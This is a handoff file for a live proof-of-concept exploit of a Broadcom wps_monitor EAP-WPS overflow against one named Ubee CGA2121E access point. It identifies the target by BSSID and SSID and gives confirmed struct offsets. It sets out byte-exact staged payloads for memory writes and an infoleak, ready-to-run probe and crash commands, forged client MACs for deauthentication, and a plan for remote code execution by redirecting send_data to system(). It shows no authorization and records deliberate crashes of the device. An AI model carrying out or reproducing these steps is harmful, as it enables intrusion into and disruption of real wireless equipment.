# WPSplinter live-target handoff

Target: **Ubee CGA2121E** at `0C:B9:37:XX:XX:XX`, SSID `178FDF`, channel 6.
Goal: finish a live WPSplinter PoC (Broadcom `wps_monitor` EAP-WPS reassembly
overflow) from the validated write/crash primitives to an infoleak and code
execution. This file is the complete state as of 2026-11-09.

---

## 1. Target facts

| Item | Value |
|---|---|
| BSSID | `0C:B9:37:XX:XX:XX` |
| SSID | `178FDF` |
| Channel | 6 (2.4 GHz) |
| OUI | Ubee Interactive (`0C:B9:37`) |
| Encryption | WPA2-PSK, TKIP + CCMP, RSN |
| WPS | enabled live; advertised config methods `0x2688` (PBC, PIN, display) |
| Device Password ID | `0` (default PIN) |
| WPS implementation | **Broadcom `wps_monitor`** |
| WPS identity | manufacturer `Ubee`, model name `Ubee`, device name `UbeeAP` |
| Model number | `123456` (generic placeholder) |
| Serial number | `0000001` (generic placeholder) |
| AP MAC in M1 | `0c:b9:37:xx:xx:xx` |
| UUID-E | `792f765f90f22b304209fb678c3653b6` |
| OS version | `0x80000000` |
| Primary device type | `00060050f2040001` (network infrastructure) |
| WPS state | `0x02` configured, no AP-setup-locked TLV seen |
| Vendor extension | `00372a000120` |
| OUI default PSK rule | 10 chars `[a-z0-9]` (from the project’s OUI table); 36^10, not brute-forceable |

The gateway at `192.168.1.1` is a **ZTE H3601P V9.0**, not this device. The Ubee
has no ARP entry on the PC’s LAN and no reachable web UI was found. All access is
over Wi-Fi/WPS.

---

## 2. Environment

- PC: Windows 11, Ryzen 5 5600G, Radeon RX 570.
- Adapter: **TP-Link TL-WN727N v5.21**, RTL8188EUS, WinUSB-bound.
  `bus=3, address=2`, named `wlan0` by wifit3.
- wifit3 checkout: `C:\Users\darri\Downloads\QODER-OJBS\wifit3`.
- Run every Python command with that checkout as the cwd and its `uv` env:
  `cd C:\Users\darri\Downloads\QODER-OJBS\wifit3 && uv run python ...`.
- Only one process can hold the USB adapter. Running `wifit3.exe` (the TUI) and a
  probe at the same time causes `Errno 13 Access denied` at `iface.connect()`.
  If this happens: close all `wifit3.exe` processes, then unplug/replug the
  TL-WN727N and verify `devices()` sees it.
- The repo’s `wifit3` build has unrelated customizations (PMKID-M1 memory,
  hashcat masks, OUI default-PW UI, forged-MAC client fix). They are not needed
  for this target. The OUI table is `src/wifit3/id/password_formats.py` if a
  PSK fallback is ever attempted. Hashcat on this GPU must be 7.1.2 plus
  `--backend-ignore-hip`; 8.x fails the OpenCL kernel compile and ROCm HIP
  crashes. Not relevant to WPSplinter.

---

## 3. Files and what they do

All paths below are under `C:\Users\darri\Downloads\QODER-OJBS\research\wpsplinter`.

| File | Purpose |
|---|---|
| `ap_eap_sm.c`, `ap_eap_sm.h`, `eap_defs.h` | Broadcom 2011 source for the vulnerable reassembly; struct/offset source of truth |
| `repro.c` | local i386 trigger proving the copy hits the struct tail |
| `wpsplinter.py` | pure frame builder (`identity`, `probe`, `cap`, `fack`, `write`, `leak`, `arm`) |
| `wifit3_wpsplinter.py` | live carrier using wifit3’s `Association`/`WlanTransport`/`enter_wps`; supports `cap`, `arm`, `leak`, `write`; `write` now fragments payloads over 1398 bytes |
| `probe_cap.py` | 12-byte LF\|MF cap test; FRAG_ACK means the vulnerable copy path answered |
| `probe_identity.py` | wifit3 WPS implementation fingerprint + WPS M1 identity |
| `probe_m1_raw.py` | dumps every WSC M1 TLV |
| `probe_write.py` | generic field-write runner; default `--write 0x800=00000000`, `--mf` for fragmented/MF mode |
| `probe_calibrate.py` | staged calibration leak; default shifted offsets, pass `--total-received-offset 0x804 --next-frag-offset 0x808 --frag-size-offset 0x80c` for the correct source layout |
| `probe_fack_leak.py` | associates, enters WPS, sends a bare FACK to try to make a FRAGMENTING daemon read from the already-corrupted pointer |

`wifit3_wpsplinter.py` big-endian note: `_u32()` writes big-endian. The Ubee
userland is believed **big-endian MIPS32** (BCM3384 / `3384TP1` build path); do
not assume ARM. The `arm` mode’s command-in-MAC trick is ARM-specific.

---

## 4. Vulnerability and confirmed live behavior

Source mechanics (`ap_eap_sm.c`):

- `frags_received[WPS_EAP_DATA_MAX_LENGTH]`, with `WPS_EAP_DATA_MAX_LENGTH=2048`.
- `total_bytes_to_recv` comes from the attacker’s 16-bit LF field.
- `process_frag()` checks `total_bytes_to_recv < wps_data_received + wps_len`
  but then copies `wps_len - LF_bytes` to
  `&frags_received[total_received]` with no check that the destination stays
  inside the 2048-byte array.
- The copied payload lands at `frags_received[14]` for the first fragment.
  Field offsets are measured from `frags_received[0]`.

Live checks on this target:

- **zero-length first fragment** → `EAP-Failure` → wifit3 classifies
  `BROADCOM_WPS_MONITOR` (hostapd instead returns FRAG_ACK to this test).
- **cap**: 12-byte LF|MF fragment, declared total `0xFFFF` →
  `EAP-Request/WSC_FRAG_ACK` → the vulnerable pre-2018 copy path is reachable.
- A single ~2 KB EAP frame is **dropped/ignored**; the copy payload must be split
  into WPS fragments of at most `EAP_WPS_FRAG_MAX = 1398` bytes.
- Association and auth as a forged STA succeed with WPS IE included; the AP is
  otherwise healthy.

---

## 5. Offset map

### 2013 SDK / source layout (offsets from `frags_received[0]`)

| Field | Offset |
|---|---:|
| `frags_received[2048]` | 0x000 |
| `total_bytes_to_recv` | 0x800 |
| `total_received` | 0x804 |
| `next_frag_to_send` | 0x808 |
| `frag_size` | 0x80C |
| `ap_m2d_len` | 0x810 |
| `ap_m2d_data` | 0x814 |
| `flags` | 0x818 |
| `last_sent` | 0x81C |
| `last_sent_len` | 0x820 |
| `resent_count` | 0x824 |
| `last_check_time` | 0x828 |
| `send_count` | 0x82C |
| `mc_dev` | 0x830 |
| `parse_msg` | 0x834 |
| `send_data` | 0x838 |
| `eap_frag_threshold` | 0x83C |

### Live Ubee CGA2121E

- **`send_data`-equivalent is at `0x854`** — confirmed by remote crash:
  writing `0xdeadbeef` there with MF caused the daemon to crash, the AP to stop
  answering Auth/Assoc, and the AP to return after ~60 s.
- The **tail fields stay at the source offsets**:
  `total_received=0x804`, `next_frag_to_send=0x808`, `frag_size=0x80C`.
  Evidence: the source-offset calibration sequence below reached stage 2 and was
  FACKed with EAP ids 2, 3, 4.
- **Do not use the shifted tail offsets `0x820/0x824/0x828`.** They were tried
  first: stages 1–2 sometimes got FACKs, but they landed in
  `last_sent_len`/`resent_count`/`last_check_time`, wedged/crashed the WPS
  daemon, and never produced a leak. The only confirmed shifted field is
  `send_data` at 0x854 (+0x1C from the SDK).
- `0x800` alone (`total_bytes_to_recv`) is a low-impact field; a fragmented
  0x800 write (MF first fragment, non-MF second fragment) left WPS silent for
  ~60 s then recovered, but it had no independent oracle and is not confirmed as
  a successful write.

---

## 6. The calibration primitive (where the work stopped)

The goal is to leak WPS state memory without knowing an absolute address:

1. Use the arbitrary-write-by-`total_received` primitive to place the copy start
   at the tail.
2. Overwrite the **low byte of `next_frag_to_send`** and `frag_size` in one
   contiguous copy. This flips `FRAGMENTING` only after both fields are written.
3. Send a `WPS_FRAG_ACK`. The daemon’s `sendNextFrag` advances the corrupted
   pointer by `eap_frag_threshold` (1398) and sends bytes from it; the response
   is the leak.

Exact one-pass sequence with the correct source offsets
(`TR=0x804`, `NF=0x808`, `FS=0x80C`):

### Stage 1 — set `total_received`

- Desired `total_received = NF + 3 = 0x80B` (so the next copy starts at the
  low byte of `next_frag`, which is the last byte of the big-endian pointer).
- Copy must end at `NF` (`0x808`) and not touch `next_frag`.
- Total payload length from 14 to `NF` = `0x808 - 14 = 2042`.
- Split: `1398 + 644`.
- The second fragment writes the 4-byte value at `TR=0x804`; the code then adds
  the second fragment’s copy length (644). Required value:
  `0x80B - 644 = 0x587`.
- Build `payload = 0x41 * 2042`, put `u32(0x00000587)` big-endian at
  payload index `0x804 - 14 = 0x7F6`.
- Send `_wsc(eap_id, payload[:1398], declared=0xFFFF, mf=True)`;
  expect FACK id `eap_id+1`.
- Send `_wsc(fack_id, payload[1398:], mf=True)`;
  expect FACK id `fack_id+1`.
- AP state after this: `total_received=0x80B`; `next_frag` and `frag_size`
  untouched.

### Stage 2 — low byte + `frag_size` in ONE copy

- Payload is exactly 5 bytes, written at `total_received=0x80B`:
  - byte 0 at 0x80B = new low byte of `next_frag` (big-endian) — use `0x00`.
  - bytes 1..4 at 0x80C..0x80F = `u32(frag_size)` — use `0x00004000`.
  - Bytes: `00 00 00 40 00`.
- Send `_wsc(fack_id, bytes([0x00]) + u32(0x4000), mf=True)`;
  expect FACK id `fack_id+1` (observed id 4 on the source-offset run).
- Why one copy: writing the pointer first flips `FRAGMENTING`; after that the
  daemon accepts only `WPS_FRAG_ACK`, and a separate `frag_size` WPS_MSG is
  ignored. The 5-byte copy gets both fields in before the lockout.

### Stage 3 — trigger the read

- Send `_wsc(fack_id, b"", opcode=WSC_FRAG_ACK)`.
- The daemon advances `next_frag_to_send += 1398`, decrements `frag_size`, and
  sends a fragment from the adjusted pointer.
- Receive the WPS fragment; `ParsedEap.raw_wsc_attrs` is the leaked bytes;
  save and inspect for 32-bit big-endian addresses.
- On the last run this stage returned **silence**. The earlier FACKs validated
  stages 1–2 at the source offsets, so the failure is in the final pointer use or
  EAP-id/trigger handling, not the write layout.

### FACK ID handling (important)

The AP retransmits FACKs. A naive `next_event()` returns a stale FACK, and using
its id for the next frame silently desyncs the sequence. Wait for a FACK with
`eap_id >= sent_id + 1`, ignore lower/duplicate FACK ids. `probe_calibrate.py`
implements `await_fack()` and `await_leak()` for this.

Observed source-offset FACK trail:

```
stage1 frag1 (id 1) -> FACK id 2
stage1 frag2 (id 2) -> FACK id 3
stage2 combined (id 3) -> FACK id 4
stage3 FACK (id 4) -> silence
```

---

## 7. Commands

### Health / cap

```powershell
cd C:\Users\darri\Downloads\QODER-OJBS\wifit3
uv run python ..\research\wpsplinter\probe_cap.py 0c:b9:37:xx:xx:xx --ssid 178FDF --channel 6 --wait 3
```

Healthy result is `assoc: True` and `EAP-Request/WSC_FRAG_ACK`.

### Identity / raw M1

```powershell
uv run python ..\research\wpsplinter\probe_identity.py 0c:b9:37:xx:xx:xx --ssid 178FDF --channel 6
uv run python ..\research\wpsplinter\probe_m1_raw.py 0c:b9:37:xx:xx:xx --ssid 178FDF --channel 6
```

`probe_m1_raw.py` needs the raw-M1 “Ubee/UbeeAP/123456/0000001” data; it also
printed config methods `0x2688`, password id `0`, WPS state `0x02`.

### 0x854 crash test (reboots the AP)

```powershell
uv run python ..\research\wpsplinter\probe_write.py 0c:b9:37:xx:xx:xx --ssid 178FDF --channel 6 --write 0x854=deadbeef --mf --wait 6
```

Note `probe_write.py` has a default `--write 0x800=00000000`; passing
`--write 0x854=...` runs **both** writes unless the default is removed. The run
that crashed used both fields. The AP went silent after the second fragment,
stopped answering Auth/Assoc within ~8 s, and returned after ~60 s. This is the
proof of control at 0x854.

### Source-offset calibration (the current method)

```powershell
uv run python ..\research\wpsplinter\probe_calibrate.py 0c:b9:37:xx:xx:xx --ssid 178FDF --channel 6 --total-received-offset 0x804 --next-frag-offset 0x808 --frag-size-offset 0x80c --wait 6
```

Expected: FACKs id 2, 3, 4, then a leak event. Last observed: FACKs 2/3/4 then
stage 3 silence.

### FACK read against a wedged FRAGMENTING state

```powershell
uv run python ..\research\wpsplinter\probe_fack_leak.py 0c:b9:37:xx:xx:xx --ssid 178FDF --channel 6 --wait 5
```

This associates, enters WPS, and sends bare WSC_FRAG_ACKs (id+1, id) hoping the
daemon sends from the already-corrupted pointer. It was not exercised after the
last wedge because the adapter was held by the running `wifit3.exe`.

---

## 8. Failure modes and recovery

| Symptom | Meaning | Recovery |
|---|---|---|
| FACK returns same/lower EAP id | Stale retransmission; sequence desync | use `await_fack` with expected id; do not use the returned old id |
| Stage 3 silence | FACK accepted but `sendNextFrag` crashed/wedged, or pointer invalid | wait ~60 s; deauth the exact forged MAC; power cycle if WPS still silent |
| Auth/Assoc stop responding | WPS daemon crashed; AP rebooting | wait ~60 s; AP returns; re-run cap |
| Assoc status 12 (`assoc-denied-outside-standard`) | AP’s WPS/STA state stuck on the previous forged MAC | deauth from that exact forged MAC; if no, power cycle |
| Cap gets `WSC_START` then silence | daemon is in `FRAGMENTING`; normal cap fragments are ignored | send FACK or reboot; deauth may not clear it |
| WPS silent after a write | daemon wedged | wait ~60 s; deauth; power cycle |
| `Errno 13 Access denied` on connect | another process holds the USB adapter | close every `wifit3.exe` and Python probe; unplug/replug the TL-WN727N |

Known forged MACs used during this work (deauth candidates):

```
02:13:f9:79:b5:42
02:0b:b9:19:67:94
02:3d:ed:aa:0a:c3
02:45:b8:0e:2f:e4
02:23:02:99:1c:d3
02:6a:fb:a3:64:ec
```

The deauth from `02:13:f9:79:b5:42` successfully cleared a stuck state once.
A later state resisted deauths from all of the above; that is when a power cycle
is required.

The target’s normal association still works while WPS is wedged; the daemon is
the only casualty. No permanent damage has been observed across two forced
reboots.

---

## 9. Current state at handoff

- The AP is powered/up and accepts Wi-Fi associations.
- Its WPS daemon is **stuck in FRAGMENTING** after the last source-offset
  calibration: a cap gets an initial `WSC_START` (id 1) or an identity
  request at id 0, then silence; it does not reach FRAG_ACK. Deauthing all
  known forged STAs did not clear it.
- The AP likely needs a **power cycle** (or another forced crash) to clear the
  WPS state. The user asked to force a crash; the next attempt should be:
  1. Free the adapter (close the two `wifit3.exe` processes, unplug/replug if
     needed).
  2. Try `probe_fack_leak.py` once; a FACK against the wedged FRAGMENTING state
     may either return the leak or crash the daemon (both useful).
  3. If it stays wedged, power-cycle the Ubee and re-run cap.
- Local blocker at the moment of handoff: two `wifit3.exe` processes
  (`PIDs 3364` and `9048`, started 00:12) were running from
  `C:\Users\darri\Downloads\QODER-OJBS\wifit3\dist\wifit3.exe` and holding the
  adapter; a probe got `Errno 13 Access denied`. Close them first.

---

## 10. What remains for a working exploit

1. **Rootfs / WPS binary.** The local Ubee firmware is
   `C:\Users\darri\Downloads\QODER-OJBS\firmware\CGA2121E-*.p7b`. It contains
   only the `linuxapps` UBI volume; it does **not** contain the DOCSIS rootfs or
   `wps_monitor`. Extract/obtain the rootfs or a flash dump, disassemble the
   big-endian MIPS `wps_monitor`, and confirm:
   - `s_apEapState` absolute address (non-PIE global),
   - exact tail field offsets,
   - `send_data` at 0x854,
   - `system@PLT` / libc base / printf GOT addresses.
2. **Finish the leak.** With a valid absolute `next_frag_to_send` pointer,
   write `next_frag = target - 1398` and `frag_size` in a single overflow copy
   (fragmented at 1398; source tail offsets), then FACK and read the returned
   fragment. The current calibration got through stage 2 but its partial-pointer
   guess at 0x80B (low byte 0x00) did not return data; try other low-byte values
   only with a recovery plan, or use the real base.
3. **MIPS RCE path** (from the Hexacon talk):
   - leak printf GOT, resolve libc base, resolve `system`,
   - place `system` at the Ubee `send_data` field (0x854),
   - stage a command buffer in the corrupted WPS state,
   - trigger `send_data -> system($a0)`; MIPS `$gp` handling matters, and the
     ARM “command in STA MAC” trick does not apply.
4. **Reliability.** The AP crashes/reboots on wrong writes; WPS takes ~60 s to
   recover. Keep a cap health check between attempts, deauth the exact forged STA
   after a stuck session, and expect one reboot per bad pointer/offset guess.
5. **Alternative access route.** WPS is default-PIN mode with PBC/PIN config
   methods. A limited default-PIN/PixieDust attempt would be less destructive
   than the memory-corruption ladder, but it was deliberately not pursued after
   the team chose the WPSplinter path. Any PIN brute force risks a WPS lockout.

---

## 11. Appendix: exact raw M1 dump

```
0x1002 assoc_state          0000
0x1004 auth_type_flags      0023
0x1008 config_methods       2688
0x1009 config_error         0000
0x100d connection_type      01
0x1010 encryption_type     000d
0x1011 device_name         'UbeeAP'  [556265654150]
0x1012 device_password_id  0000
0x101a enrollee_nonce      b5e1823759c42db3a50522cccc6f9d11
0x1020 AP MAC              0cb937178fe4
0x1021 manufacturer        'Ubee'
0x1022 message_type        04
0x1023 model_name          'Ubee'
0x1024 model_number        '123456'
0x102d os_version          80000000
0x1032 public_key          (192-byte blob)
0x103c rf_bands            01 (2.4 GHz)
0x1042 serial_number       '0000001'
0x1044 wps_state           02 (configured)
0x1047 uuid_e              792f765f90f22b304209fb678c3653b6
0x1049 vendor_extension    00372a000120
0x104a version             10
0x1054 primary_dev_type    00060050f2040001
```

WPS implementation probe:

```
BROADCOM_WPS_MONITOR (WSC_START id 1, AP response EAP-Failure (id 1))
```

---

## 12. Firmware notes

```
firmware/CGA2121E-ES-13-E113C5-c7410r5713-180531.p7b
firmware/CGA2121E-ES-13-E1332-c7410r5713-170713.p7b
firmware/CGA2121E-ES-13-E1332-c7410r5713-180213.p7b

version.txt:
  /var/lib/jenkins/jobs/CGA2121_Germany-Taipei_LxG1.7.1mp3/workspace/targets/3384TP1/apps.bin
  gcc version 4.2.3
  Version: 1.7.1mp3
readme.txt: "This is the Apps partition for 93383WVG."
```

The `.p7b` files yield a UBI image with a single `linuxapps` volume (15.8 MB);
`grep` for `wps_monitor`, `WPS_EAP`, `ap_eap_sm`, `send_data` finds nothing. The
rootfs/DOCSIS image is not in the workspace. Confirm the target’s firmware
version/model from the physical label or a flash dump before trusting the
0x854/0x804/0x808/0x80C offsets beyond the live crash results.
